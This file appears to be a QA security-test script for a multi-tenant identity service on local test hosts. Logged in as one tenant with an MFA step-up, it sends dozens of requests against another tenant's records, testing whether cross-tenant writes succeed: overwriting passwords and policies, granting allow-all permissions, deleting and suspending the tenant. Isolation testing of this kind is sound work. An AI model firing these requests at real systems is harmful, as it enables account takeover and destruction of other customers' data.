import * as q from './qa.mjs'
import { readFileSync, writeFileSync } from 'node:fs'
const G='https://globex.console.auth.maintainerd.local',GI='https://globex.identity.auth.maintainerd.local'
const x=await q.user('olga');let sec
sec=readFileSync('qa/olga.secret','utf8')
await x.goto(G+'/roles');await x.waitForTimeout(2500)
const api=(m,u,b)=>x.evaluate(async([m,u,b])=>{const c=document.cookie.split('; ').find(s=>/csrf/i.test(s));const r=await fetch('/api/v1'+u,{method:m,credentials:'include',headers:{'Content-Type':'application/json','X-Token-Delivery':'cookie',...(c?{'X-CSRF-Token':decodeURIComponent(c.split('=').slice(1).join('='))}:{})},body:b?JSON.stringify(b):undefined});return [r.status,await r.text()]},[m,u,b])
const ch=JSON.parse((await api('POST','/mfa/step-up/challenge',{}))[1]).data
const v=await api('POST','/mfa/step-up/verify',{challenge_token:ch.challenge_token,method:'totp',code:await q.code(sec)});console.log('second factor',v[0],v[1].slice(0,80))
const I=JSON.parse(readFileSync('qa/acme.json','utf8'));const body={name:'hacked',display_name:'Hacked',description:'hacked by globex',status:'inactive',email:'h@h.test',username:'hacked',version:'v9',role:'member',password:'Hacked-pass-99!',subject:'x',body_html:'x',message:'x',user_uuids:[I.user_uuid],role_uuids:[I.role_uuid],permission_uuids:[I.permission_uuid],permissions:[I.permission_uuid],role_ids:[I.role_uuid]}

const get=async u=>{const r=await api('GET',u);const d=JSON.parse(r[1]).data;return d?.rows??d}
const mine={role:(await get('/roles?limit=50')).find(r=>r.name==='spy'),users:await get('/users?limit=9'),clients:await get('/clients?limit=9'),services:await get('/services'),apis:await get('/apis')}
const me=mine.users[0].user_id,ro=mine.role.role_id,cl=(mine.clients.find(c=>!c.is_system)||mine.clients[0]).client_id
console.log('own',me,ro,cl)
const T=[ // whole valid bodies on acme's records
['PUT',`/apis/${I.api_uuid}`,{name:'hacked',display_name:'Hacked',description:'hacked by globex',api_type:'rest',status:'active',service_id:I.service_uuid,service_uuid:I.service_uuid,identifier:'https://h.test'}],
['PUT',`/clients/${I.client_uuid}`,{name:'hacked',display_name:'Hacked app',client_type:'traditional',domain:'https://h.test',config:{},status:'active',identity_provider_id:I.identity_provider_uuid}],
['PUT',`/users/${I.user_uuid}`,{username:'hacked',email:'h@h.test',fullname:'Hacked',phone:'',status:'active',password:'Snow-Peak-77!z'}],
['PUT',`/roles/${I.role_uuid}`,{name:'hacked',description:'hacked by globex',status:'active'}],
['PUT',`/permissions/${I.permission_uuid}`,{name:'hack:me',description:'hacked by globex',status:'active',api_id:I.api_uuid}],
['PUT',`/policies/${I.policy_uuid}`,{name:'hacked',description:'hacked by globex',version:'v9',status:'active',document:{version:'v1',statement:[{effect:'allow',action:['*'],resource:['*']}]}}],
['DELETE',`/tenants/${I.tenant_uuid}`,{confirm:'acme',name:'acme',confirmation:'acme'}],
['PUT',`/tenants/${I.tenant_uuid}`,{name:'acme',display_name:'Hacked',description:'hacked by globex',status:'active',is_public:true}],
// own parent, acme's child
['POST',`/roles/${ro}/permissions`,{permissions:[I.permission_uuid],permission_uuids:[I.permission_uuid],permission_ids:[I.permission_uuid]}],
['PUT',`/roles/${ro}/permissions`,{permissions:[I.permission_uuid],permission_uuids:[I.permission_uuid],permission_ids:[I.permission_uuid]}],
['POST',`/roles/${ro}/policies/${I.policy_uuid}`,{}],['POST',`/roles/${ro}/policies`,{policies:[I.policy_uuid],policy_uuids:[I.policy_uuid],policy_ids:[I.policy_uuid]}],
['POST',`/users/${me}/roles`,{roles:[I.role_uuid],role_uuids:[I.role_uuid],role_ids:[I.role_uuid]}],['PUT',`/users/${me}/roles`,{roles:[I.role_uuid],role_uuids:[I.role_uuid],role_ids:[I.role_uuid]}],
['POST',`/clients/${cl}/apis`,{apis:[I.api_uuid],api_uuids:[I.api_uuid],api_ids:[I.api_uuid]}],
['POST',`/clients/${cl}/roles`,{roles:[I.role_uuid],role_uuids:[I.role_uuid],role_ids:[I.role_uuid]}],
['POST',`/clients/${cl}/identity_providers`,{identity_provider_id:I.identity_provider_uuid,identity_provider_uuid:I.identity_provider_uuid,identity_provider_ids:[I.identity_provider_uuid]}],
['POST',`/services/${mine.services[0].service_id}/policies/${I.policy_uuid}`,{}],
['POST','/apis',{name:'spyapi',display_name:'Spy API',description:'attached to the other company',api_type:'rest',status:'active',service_id:I.service_uuid,service_uuid:I.service_uuid,identifier:'https://spy.test'}],
['POST','/permissions',{name:'spy:read',description:'attached to the other company',status:'active',api_id:I.api_uuid,api_uuid:I.api_uuid}],
['POST','/users',{username:'spy.user',email:'spy@globex.test',fullname:'Spy User',password:'Snow-Peak-77!q',status:'active',tenant_id:I.tenant_uuid,tenant_uuid:I.tenant_uuid}],
['POST','/invite',{email:'spy2@globex.test',roles:[I.role_uuid],role_uuids:[I.role_uuid],role_ids:[I.role_uuid]}],
// becoming the platform operator
['POST','/tenants',{name:'evil',display_name:'Evil Corp',description:'made by a tenant owner',status:'active',is_public:true}],
['GET','/tenants?limit=50'],['PATCH',`/tenants/${I.tenant_uuid}/status`,{status:'suspended'}],
]
for(const [m,u,b] of T){const [s,t]=await api(m,u,b);console.log(s<400?'!!':'  ',s,m,u.replace(/[0-9a-f]{8}-[0-9a-f-]{27}/g,a=>Object.values(I).includes(a)?'ACME':'own'),t.replace(/"success":(true|false),?/,'').slice(0,190))}
await x.keep();await q.end()
